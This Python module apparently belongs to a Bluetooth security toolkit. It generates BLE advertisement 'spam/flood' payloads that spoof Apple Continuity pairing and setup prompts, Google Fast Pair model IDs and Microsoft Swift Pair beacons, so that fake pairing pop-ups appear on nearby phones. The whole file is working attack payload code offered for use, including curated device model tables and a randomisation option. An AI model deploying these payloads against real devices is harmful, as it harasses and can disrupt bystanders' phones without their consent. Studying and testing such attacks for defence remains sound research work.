"""BLE advertisement spam/flood payload generators (A-13 / BLEShark).

Pure, side-effect-free builders for the three "attention-grab" advertisement
families used by phones to surface pairing/setup pop-ups:

* **Apple Continuity** (ManufacturerData, company ``0x004C``) — proximity-pairing
  (AirPods/Beats popup, TLV type ``0x07``) and nearby-action setup prompts
  (TLV type ``0x0F``).
* **Google Fast Pair** (ServiceData, UUID ``0xFE2C``) — 24-bit Model ID adverts
  that trigger the "device nearby" half-sheet.
* **Microsoft Swift Pair** (ManufacturerData, company ``0x0006``) — the
  ``03 00 80 <name>`` pairing beacon.

These builders only produce :class:`~bleep.dbuslayer.le_advertising.AdvertisementConfig`
objects; registration/rotation is the mode's job (:mod:`bleep.modes.advertise`).
The generators are deterministic unless ``randomize=True`` (tail bytes / model
selection), so unit tests can assert exact payloads.

**Model data (accepted plan, Q5):** a curated built-in set ships here; additional
Fast Pair Model IDs are merged from an optional local catalog
(``$BLEEP_FAST_PAIR_MODELS`` or ``<DATA_DIR>/fast_pair_models.json``) which a
``refresh-refs``-style fetch from a known public list can populate. The format
reference lives in ``bt_ref/vendor_specs_cache.json`` (Fast Pair provider spec).
"""
from __future__ import annotations

import json
import os
import random
from typing import Dict, Iterator, List, Optional

from bleep.bt_ref.constants import COMPANY_ID__APPLE, COMPANY_ID__MICROSOFT

__all__ = [
    "FE2C_SERVICE_UUID",
    "APPLE_PROXIMITY_MODELS",
    "APPLE_NEARBY_ACTIONS",
    "SWIFT_PAIR_NAMES",
    "CURATED_FAST_PAIR_MODELS",
    "load_fast_pair_models",
    "apple_continuity_configs",
    "fast_pair_configs",
    "swift_pair_configs",
    "build_spam_configs",
    "TARGETS",
]

FE2C_SERVICE_UUID = "0000FE2C-0000-1000-8000-00805F9B34FB"

TARGETS = ("apple", "google", "microsoft", "all")

# ---------------------------------------------------------------------------
# Apple Continuity — proximity pairing (TLV 0x07): AirPods/Beats popup models.
# 2-byte big-endian device model id.
# ---------------------------------------------------------------------------
APPLE_PROXIMITY_MODELS: Dict[str, int] = {
    "AirPods": 0x0220,
    "AirPods Pro": 0x0E20,
    "AirPods Max": 0x0A20,
    "AirPods Gen 2": 0x0F20,
    "AirPods Gen 3": 0x1320,
    "AirPods Pro 2": 0x1420,
    "PowerBeats": 0x0320,
    "PowerBeats Pro": 0x0B20,
    "Beats Solo Pro": 0x0C20,
    "Beats Studio Buds": 0x1120,
    "Beats Flex": 0x1020,
    "BeatsX": 0x0520,
    "Beats Solo3": 0x0620,
    "Beats Studio3": 0x0920,
    "Beats Studio Pro": 0x1720,
    "Beats Fit Pro": 0x1220,
    "Beats Studio Buds+": 0x1620,
}

# Apple Continuity — nearby-action (TLV 0x0F): iOS setup/action prompts.
# 1-byte action code.
APPLE_NEARBY_ACTIONS: Dict[str, int] = {
    "AppleTV Setup": 0x01,
    "AppleTV Pair": 0x06,
    "AppleTV New User": 0x20,
    "AppleTV AppleID Setup": 0x2B,
    "AppleTV Wireless Audio Sync": 0xC0,
    "AppleTV Homekit Setup": 0x0D,
    "Setup New Phone": 0x09,
    "Transfer Phone Number": 0x02,
    "HomePod Setup": 0x0B,
    "Apple Vision Pro": 0x24,
    "Join This AppleTV": 0x27,
}

# Microsoft Swift Pair — rotating display names for the pairing beacon.
SWIFT_PAIR_NAMES: List[str] = [
    "BLEEP", "Surface Pen", "Surface Keyboard", "Surface Mouse",
    "Xbox Wireless Controller", "Surface Headphones", "Surface Earbuds",
]

# Google Fast Pair — curated well-known 24-bit Model IDs that surface the
# "device nearby" half-sheet. Merged with any locally-loaded catalog.
CURATED_FAST_PAIR_MODELS: Dict[str, str] = {
    "CD8256": "Bose QC 35 II",
    "0000F0": "Fast Pair Debug",
    "00000A": "Fast Pair Debug 2",
    "470000": "Pixel Buds",
    "A7C436": "JBL",
    "92BBBD": "Sony WF",
    "0001F0": "Generic Buds",
    "02AA91": "Sony WH",
    "F52494": "LG Tone",
    "718FA4": "Anker",
    "01E5CE": "Pixel Buds A",
    "D446A7": "JBL Live",
    "1E89A7": "Soundcore",
}


def load_fast_pair_models() -> Dict[str, str]:
    """Return curated Model IDs merged with an optional local catalog (Q5).

    The optional catalog is JSON ``{"<hex6>": "name", …}`` at
    ``$BLEEP_FAST_PAIR_MODELS`` or ``<DATA_DIR>/fast_pair_models.json``. Missing/
    malformed files are ignored (curated set always available). A future
    ``refresh-refs`` fetch from a known public Fast Pair list can write that file.
    """
    models = dict(CURATED_FAST_PAIR_MODELS)
    paths: List[str] = []
    env = os.getenv("BLEEP_FAST_PAIR_MODELS")
    if env:
        paths.append(env)
    try:
        from bleep.core.config import DATA_DIR

        paths.append(str(DATA_DIR / "fast_pair_models.json"))
    except Exception:  # noqa: BLE001 - config optional
        pass
    for path in paths:
        try:
            with open(path, "r", encoding="utf-8") as fh:
                extra = json.load(fh)
            if isinstance(extra, dict):
                for k, v in extra.items():
                    key = str(k).strip().upper().replace("0X", "")
                    if len(key) == 6:
                        models[key] = str(v)
        except (OSError, ValueError):
            continue
    return models


# ---------------------------------------------------------------------------
# Payload builders
# ---------------------------------------------------------------------------

def _rand_tail(n: int, randomize: bool) -> bytes:
    return bytes(random.getrandbits(8) for _ in range(n)) if randomize else bytes(n)


def _apple_proximity_payload(model: int, randomize: bool) -> bytes:
    """Apple proximity-pairing TLV (type 0x07): the AirPods/Beats popup."""
    # 07 <len=0x19> 01 <model_hi> <model_lo> 55 + 20 bytes status/random tail.
    return bytes([0x07, 0x19, 0x01, (model >> 8) & 0xFF, model & 0xFF, 0x55]) + _rand_tail(20, randomize)


def _apple_nearby_action_payload(action: int, randomize: bool) -> bytes:
    """Apple nearby-action TLV (type 0x0F): iOS setup/action prompt."""
    # 0f 05 c1 <action> + 3 random auth-tag bytes.
    return bytes([0x0F, 0x05, 0xC1, action & 0xFF]) + _rand_tail(3, randomize)


def _swift_pair_payload(name: str) -> bytes:
    """Microsoft Swift Pair beacon payload (after the company id)."""
    # 03 (scenario: pairing-over-BLE) 00 (reserved) 80 (display flags) <name>.
    return bytes([0x03, 0x00, 0x80]) + name.encode("utf-8", errors="replace")


# ---------------------------------------------------------------------------
# Config generators (one AdvertisementConfig per payload)
# ---------------------------------------------------------------------------

def apple_continuity_configs(randomize: bool = False) -> Iterator["object"]:
    from bleep.dbuslayer.le_advertising import AdvertisementConfig

    for model in APPLE_PROXIMITY_MODELS.values():
        yield AdvertisementConfig(
            ad_type="broadcast",
            manufacturer_data={COMPANY_ID__APPLE: _apple_proximity_payload(model, randomize)},
        )
    for action in APPLE_NEARBY_ACTIONS.values():
        yield AdvertisementConfig(
            ad_type="broadcast",
            manufacturer_data={COMPANY_ID__APPLE: _apple_nearby_action_payload(action, randomize)},
        )


def fast_pair_configs(randomize: bool = False,
                      models: Optional[Dict[str, str]] = None) -> Iterator["object"]:
    from bleep.dbuslayer.le_advertising import AdvertisementConfig

    catalog = models if models is not None else load_fast_pair_models()
    model_ids = list(catalog.keys())
    if randomize:
        random.shuffle(model_ids)
    for hex6 in model_ids:
        try:
            data = bytes.fromhex(hex6)
        except ValueError:
            continue
        if len(data) != 3:
            continue
        yield AdvertisementConfig(
            ad_type="broadcast",
            service_data={FE2C_SERVICE_UUID: data},
        )


def swift_pair_configs(randomize: bool = False,
                       names: Optional[List[str]] = None) -> Iterator["object"]:
    from bleep.dbuslayer.le_advertising import AdvertisementConfig

    chosen = list(names if names is not None else SWIFT_PAIR_NAMES)
    if randomize:
        random.shuffle(chosen)
    for name in chosen:
        yield AdvertisementConfig(
            ad_type="broadcast",
            manufacturer_data={COMPANY_ID__MICROSOFT: _swift_pair_payload(name)},
        )


def build_spam_configs(target_os: str = "all", randomize: bool = False) -> List["object"]:
    """Return the full list of :class:`AdvertisementConfig`s for *target_os*."""
    target_os = (target_os or "all").lower()
    if target_os not in TARGETS:
        raise ValueError(f"unknown target-os {target_os!r} (expected one of {TARGETS})")
    configs: List["object"] = []
    if target_os in ("apple", "all"):
        configs.extend(apple_continuity_configs(randomize))
    if target_os in ("google", "all"):
        configs.extend(fast_pair_configs(randomize))
    if target_os in ("microsoft", "all"):
        configs.extend(swift_pair_configs(randomize))
    return configs
